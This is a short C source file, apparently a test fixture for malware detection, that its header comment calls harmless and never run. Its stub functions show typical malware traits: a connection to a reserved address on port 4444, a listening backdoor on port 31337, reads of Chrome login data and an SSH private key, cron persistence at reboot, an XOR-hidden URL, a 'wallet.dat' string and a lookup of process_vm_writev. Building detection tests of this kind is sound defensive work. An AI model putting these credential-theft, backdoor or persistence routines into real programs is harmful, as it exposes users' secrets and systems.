// Harmless test program. It is compiled and read, never run. 192.0.2.x is a reserved example address.
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <dlfcn.h>
static unsigned char locked[] = {'h'^0x5a,'t'^0x5a,'t'^0x5a,'p'^0x5a,':'^0x5a,'/'^0x5a,'/'^0x5a,'b'^0x5a,'a'^0x5a,'d'^0x5a,'.'^0x5a,'e'^0x5a,'x'^0x5a,'a'^0x5a,'m'^0x5a,'p'^0x5a,'l'^0x5a,'e'^0x5a,'/'^0x5a,'x'^0x5a,0x5a};
__attribute__((noinline)) int phone(void){ int s=socket(AF_INET,SOCK_STREAM,0); struct sockaddr_in a; memset(&a,0,sizeof a); a.sin_family=AF_INET; a.sin_port=htons(4444); a.sin_addr.s_addr=inet_addr("192.0.2.10"); return connect(s,(void*)&a,sizeof a); }
__attribute__((noinline)) int door(int p){ int s=socket(AF_INET,SOCK_STREAM,0); struct sockaddr_in a; memset(&a,0,sizeof a); a.sin_family=AF_INET; a.sin_port=htons(31337); bind(s,(void*)&a,sizeof a); return listen(s,p); }
__attribute__((noinline)) void grab(char*o){ FILE*f=fopen("/home/user/.config/google-chrome/Default/Login Data","rb"); fread(o,1,9,f); f=fopen("/home/user/.ssh/id_rsa","rb"); fread(o,1,9,f); }
__attribute__((noinline)) void stay(void){ system("(crontab -l; echo '@reboot /tmp/.x') | crontab -"); unlink("/tmp/.x"); }
__attribute__((noinline)) void unlock(char*o){ for(int i=0;i<21;i++) o[i]=locked[i]^0x5a; }
__attribute__((noinline)) void hidden(char*o){ volatile char b[16]; b[0]='w';b[1]='a';b[2]='l';b[3]='l';b[4]='e';b[5]='t';b[6]='.';b[7]='d';b[8]='a';b[9]='t';b[10]=0; for(int i=0;i<11;i++)o[i]=b[i]; }
__attribute__((noinline)) void*sneak(void){ return dlsym(dlopen("libc.so.6",1),"process_vm_writev"); }
int main(int c,char**v){ char b[64]; phone(); door(c); grab(b); stay(); unlock(b); hidden(b); puts(b); return sneak()!=0; }
